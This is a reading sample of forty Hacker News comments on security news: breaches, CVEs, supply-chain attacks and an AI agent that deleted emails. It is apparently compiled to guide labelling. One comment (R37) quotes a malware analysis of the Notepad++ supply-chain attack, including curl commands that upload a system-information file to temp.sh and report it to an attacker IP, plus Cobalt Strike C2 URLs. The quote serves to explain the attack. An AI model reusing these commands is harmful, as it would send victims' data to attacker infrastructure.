# Reading sample (Milestone 1)

Read these before designing any labels. Note what makes some feel more substantial than others.

---

### R01 · Framework discloses data breach via Metabase 0-day
<https://news.ycombinator.com/item?id=49207714>

Business intelligence, vendor free: I'm done buying from them. Call it harsh, that's fine. That's business, baby.

---

### R02 · Meta Security Researcher's AI Agent Accidentally Deleted Her Emails
<https://news.ycombinator.com/item?id=49509802>

> The nondeterminism and chaotic nature of LLM output is enough to rule them out as a reasonable foundation for any fully automated system that would be controlling anything potentially dangerous or damaging.

You could say the same for humans. The difference is that humans have been conditioned to be extra cautious about things that could get them fired, and there is no benchmark for Meta's model developers to benchmax about that.

---

### R03 · Meta Security Researcher's AI Agent Accidentally Deleted Her Emails
<https://news.ycombinator.com/item?id=49507946>

Write only would be /dev/null. Not much use for a backup.

I think you mean write once read many!

And those dropped off in popularity decades ago, laziness and cost, centralised storage, snapshots which are “good enough” (but aren’t)

If companies didn’t learn from ransomware they aren’t going to learn from AI

---

### R04 · Security advisory: Critical remote code execution vulnerabilities, update now
<https://news.ycombinator.com/item?id=50181580>

It's not exactly a common situation. This is an emergency for many people. They are vulnerable and unprotected, and UNABLE TO PATCH their PHP... what do you recommend them to do?

This is MIT open source, run it through your own LLM. If you find a bug, submit a fix.

If you're paranoid, launch it as a Linux user with no access to any files. It's just supposed to proxy some network requests.

---

### R05 · Revolut confirms customer data breach through fake government requests
<https://news.ycombinator.com/item?id=49686572>

Here in Latvia, anything the government ever sends you of any importance is cryptographicaly signed. Not bulletproof, but that should be a baseline we demand in this age.

---

### R06 · OpenAI bots knew about the RubyGems caching vulnerability
<https://news.ycombinator.com/item?id=49717153>

Yes, those 2 are the same. But our KGB is saying “the microphone in your house is spying on you, it’s not us, the microphone broke containment”.

---

### R07 · Disrupting supply chain attacks on NPM and GitHub Actions
<https://news.ycombinator.com/item?id=49112452>

This isn't about npm, it's about who publishes to npm. This isn't a grocery story.

---

### R08 · Launch HN: machine0 (YC S26) – Persistent CPU and GPU VMs from the CLI
<https://news.ycombinator.com/item?id=49369315>

Would you please stop posting these links? You're well over the line into spamming, and we're getting complaints.

---

### R09 · CERT is releasing six CVEs for serious security vulnerabilities in dnsmasq
<https://news.ycombinator.com/item?id=48116291>

DD-WRT is also on point...

https://github.com/mirror/dd-wrt/issues/465

https://svn.dd-wrt.com/changeset/64944

https://svn.dd-wrt.com/changeset/64905

The release is "coming soon".

---

### R10 · Incident Report: CVE-2024-YIKES
<https://news.ycombinator.com/item?id=48090207>

"left-justify" absolutely slayed me :)

---

### R11 · Meta Security Researcher's AI Agent Accidentally Deleted Her Emails
<https://news.ycombinator.com/item?id=49508221>

I feel like every time this conversation comes up now someone has to remind everyone that an LLM is just a mathematical model. An LLM can't do anything except produce a stream of output tokens. The problems we keep seeing are tools that interpret those output tokens as actionable instructions without an adequate framework and safeguards for how they operate.

Data from LLMs being processed by these tools should be treated the same as any external input into any software system: parse - don't validate - to convert to a systematic representation with deterministic consequences and then consider those consequences within a clearly defined and limited framework. You never trust data from external sources verbatim. And you never try to use vague human language when you need to describe precise technical details unambiguously.

We learned these lessons a very long time ago in programming. It's why we have programming languages in the first place among countless other examples. But way too many people are so infatuated with LLMs and agents that they've already forgotten the basic principles of their craft after only a few months.

---

### R12 · iOS 26.2 fixes 20 security vulnerabilities, 2 actively exploited
<https://news.ycombinator.com/item?id=46266331>

Somehow my phone auto-updated to iOS 26. My advice is don't do it. Litreally everything is worse.

Apple use to put function first, then form followed, then polished till it was a natural experience.

---

### R13 · Curl will not accept vulnerability reports during July 2026
<https://news.ycombinator.com/item?id=48539143>

> This seems like a lot of extra work

Music to the ears of a workaholic :)

Seriously, that'd be nice if everyone would do this (and I do it now, very strictly) but I also know how easy for one to start blurring the lines between work and personal lives.

---

### R14 · LastPass notifies users of yet another data breach
<https://news.ycombinator.com/item?id=48673676>

But the phone number you have is not 100% in your control. I had AT&T flub something and I lost my number and they assigned me a new one (I was chanting my plan just after they did some merging with someone). Granted its unlikely but I would still use defense in depth and not have password reset be my only login method.

---

### R15 · Tell HN: 2x PHP RCE CVEs with CVSS 10.0 Incoming
<https://news.ycombinator.com/item?id=50175072>

Yes it's now Wednesday, but Thursday was originally correct.  Because of this HN post, it's been moved up to tomorrow.

---

### R16 · Revolut confirms customer data breach through fake government requests
<https://news.ycombinator.com/item?id=49685920>

Revolut are well known for using automated systems for all support and it being difficult/impossible to talk to an actual human

---

### R17 · Microsoft's stance on zero day exploits is a dumpster fire of their own making
<https://news.ycombinator.com/item?id=48316318>

> Microsoft's stance on zero day exploits is a dumpster fire of their own making

The words "'s stance on zero day exploits" are unnecessary in the above sentence.

---

### R18 · Several Linux kernel vulnerabilities accidentally posted to public mailing list
<https://news.ycombinator.com/item?id=50200113>

No, that's share the bug/where the bad code. Do not share the code that exploits the bug, aka the reproducer, publicly. That part is often much harder to write, but it proves the bug is actually exploitable and not just a bug that isn't actually exploitable.

---

### R19 · Launch HN: machine0 (YC S26) – Persistent CPU and GPU VMs from the CLI
<https://news.ycombinator.com/item?id=49350756>

Hi! We're not the cheapest compute on the market. But we are cheaper than most sandbox providers / neoclouds. And customers are happy to pay for agent first DX coupled with the performance and reliability you expect from an established cloud.

---

### R20 · CVE-2026-31431: Copy Fail vs. rootless containers
<https://news.ycombinator.com/item?id=48021723>

Nowhere in the article is mentioned user namespaces completely mitigate the vulnerability, page cache corruption still happens but not being able to obtain root in the target host increases the attack vector to more than just a one liner into having to figure out whether specific shared base image layers are in use and by whom and by what binaries (think of a shared CI platform like the one we run for GNOME).

---

### R21 · Curl will not accept vulnerability reports during July 2026
<https://news.ycombinator.com/item?id=48538476>

I'm surprised, typically we don't all take vacation at the same time, but stagger it.

---

### R22 · CERT is releasing six CVEs for serious security vulnerabilities in dnsmasq
<https://news.ycombinator.com/item?id=48113434>

Looks like the version in stable is 2.91, which was released within a couple months of trixie. It's not 'ancient' by any stretch.

FWIW the fixes referenced here are already fixed in trixie: https://security-tracker.debian.org/tracker/source-package/dnsmasq

---

### R23 · OpenAI bots knew about the RubyGems caching vulnerability
<https://news.ycombinator.com/item?id=49713104>

Cool. If they’re taking literally all of the risk, should they get literally all of the rewards? Nothing for shareholders, nothing for employees? Or do you want capital liability for less than complete benefit?

---

### R24 · Small models also found the vulnerabilities that Mythos found
<https://news.ycombinator.com/item?id=47734541>

There is absolutely zero reason to believe you could use this same approach to find  and exploit vulns without Mythos finding them first. We already know that older LLMs can’t do what Mythos has done. Anthropic and others have been trying for years.

---

### R25 · Several Linux kernel vulnerabilities accidentally posted to public mailing list
<https://news.ycombinator.com/item?id=50197165>

You are misrepresenting the premise. The premise is "if you found a bug with a COTS toolkit, others using the same toolkit may also find this bug easily". The second assumption is that many people are using the same COTS toolkit, which seems uncontested in my eyes as there's only a handful models in wide circulation.

---

### R26 · Big Fish: Exploiting a 37-Year-Old Kernel Bug in OpenBSD
<https://news.ycombinator.com/item?id=50132667>

>> someone has made a talk validating the marketing with the actual reality

That was as of 6.6, circa 2019, to be clear. I'd be interested in what they would have to say about 7.9 at present.

---

### R27 · PHP2Shell: Exploitation attempts and remediation trends
<https://news.ycombinator.com/item?id=50261877>

It is an old, bad language and interpreter, so it's widely used and lacks an investment of money, effort and talent. Perfect target for exploitation.

---

### R28 · Reverse engineering a $1B Legal AI tool exposed 100k+ confidential files
<https://news.ycombinator.com/item?id=46137960>

Thank you bearsyankees for keeping us informed.

---

### R29 · CERT is releasing six CVEs for serious security vulnerabilities in dnsmasq
<https://news.ycombinator.com/item?id=48120637>

I'm personally not against Rust rewrites in principle. But doing them in this drive-by hostile manner, esp. with non-GNU licenses smells "hostile takeover" for me, and dismantling core free software utilities is not nice in general.

> Ideally we'd have a better way of navigating platform idiosyncrasies or better system APIs

I believe trying to make something idiot-proof just generates better idiots, so I prefer having thinner abstractions on the lower level for maintenance, simplicity and performance reasons. The real solution is better documentation, but who values good documentation?

Graybeards and their apprentices, mostly from my experience. I personally still live with reference docs rather than AI prompts, and it serves me well.

---

### R30 · Incident CVE-2026-LGTM
<https://news.ycombinator.com/item?id=48687807>

It... really couldn't? Step 3 in this fictional chain would never happen with a HITL.

I honestly can't tell with comments like this whether folks have too much respect for AI, or to little respect for people...

---

### R31 · Tell HN: 2x PHP RCE CVEs with CVSS 10.0 Incoming
<https://news.ycombinator.com/item?id=50173105>

It sounds like the upcoming ones are 2026-109618/109619, not 9618/9619

---

### R32 · Revolut confirms customer data breach through fake government requests
<https://news.ycombinator.com/item?id=49685094>

Yeah, not sure if Revolut is the fintech that's portrayed in the last season of The Industry.

---

### R33 · PHP2Shell: Exploitation attempts and remediation trends
<https://news.ycombinator.com/item?id=50261690>

> claims they have an "universal" exploit

That's not correct. He claims they have A exploit. Based on the nature of the vuln, I assume every one that works in the are would be very careful to claim a universal exploit, and the comment by Mr. Guido seems to be align with that.

> This looks like a trap. We have a working RCE that would claim this, but I don't want to demonstrate that because it might leak what we built to others. We still have a window for people to patch and I don't want to risk that.

So what he seems to be saying (My interpretation) is "I don't want to demonstrate thus risking giving ideas to other people regarding hhow to build exploits"

The steal my bitcoin exploit works for a specific stak, and that is the reason why the person that set that up did publish certain information in the site itself (reduced phpinfo)

---

### R34 · LastPass notifies users of yet another data breach
<https://news.ycombinator.com/item?id=48674403>

I had one of their salesmen harassing me back in 2018 or 2019 when one of their many breeches hit. I said "this is why."

---

### R35 · CVE-2026-31431: Copy Fail vs. rootless containers
<https://news.ycombinator.com/item?id=48020479>

In golf, lower scores are better.

---

### R36 · Big Fish: Exploiting a 37-Year-Old Kernel Bug in OpenBSD
<https://news.ycombinator.com/item?id=50120157>

They clearly have some AI-generated write-ups, which I guess is fine for utilitarian stuff like that, but the post in question appears to be entirely human.

---

### R37 · Notepad++ supply chain attack breakdown
<https://news.ycombinator.com/item?id=46883835>

running apps in a sandbox is ok, but remember to disable internet access. A text editor should not require it, and can be used to exfiltrate the text(s) you're editing.

    When started, it sends a heartbeat containing system information to the attackers. This is done through the following steps:

    3 Then it uploads the 1.txt file to the temp[.]sh hosting service by executing the curl.exe -F "file=@1.txt" -s https://temp.sh/upload command;
    4 Next, it sends the URL to the uploaded 1.txt file by using the curl.exe --user-agent "https://temp.sh/ZMRKV/1.txt" -s http://45.76.155[.]202

--

    The Cobalt Strike Beacon payload is designed to communicate with the cdncheck.it[.]com C2 server. For instance, it uses the GET request URL https://45.77.31[.]210/api/update/v1 and the POST request URL https://45.77.31[.]210/api/FileUpload/submit.

--

    The second shellcode, which is stored in the middle of the file, is the one that is launched when ProShow.exe is started. It decrypts a Metasploit downloader payload that retrieves a Cobalt Strike Beacon shellcode from the URL https://45.77.31[.]210/users/admin

---

### R38 · Keyv and friends compromised in active Shai-Hulud supply chain attack
<https://news.ycombinator.com/item?id=49172258>

No build script control though.

---

### R39 · New Nginx Exploit
<https://news.ycombinator.com/item?id=48146520>

For this particular bug, for that to apply, you need some sort of oracle which tells that you are actually in the same child process that skips re-randomization before you can reduce the entropy. Based on this post, I cannot see that there is stable oracle to tell that?

---

### R40 · LastPass notifies users of yet another data breach
<https://news.ycombinator.com/item?id=48673437>

Not installing the infected package of course.

It's worth noting that this is not 'their marketing provider' what they do is load 30 different providers for some reason, to maximize the reach of their data sharing and advertising network. Well, their network reached too far and touched an infected node.

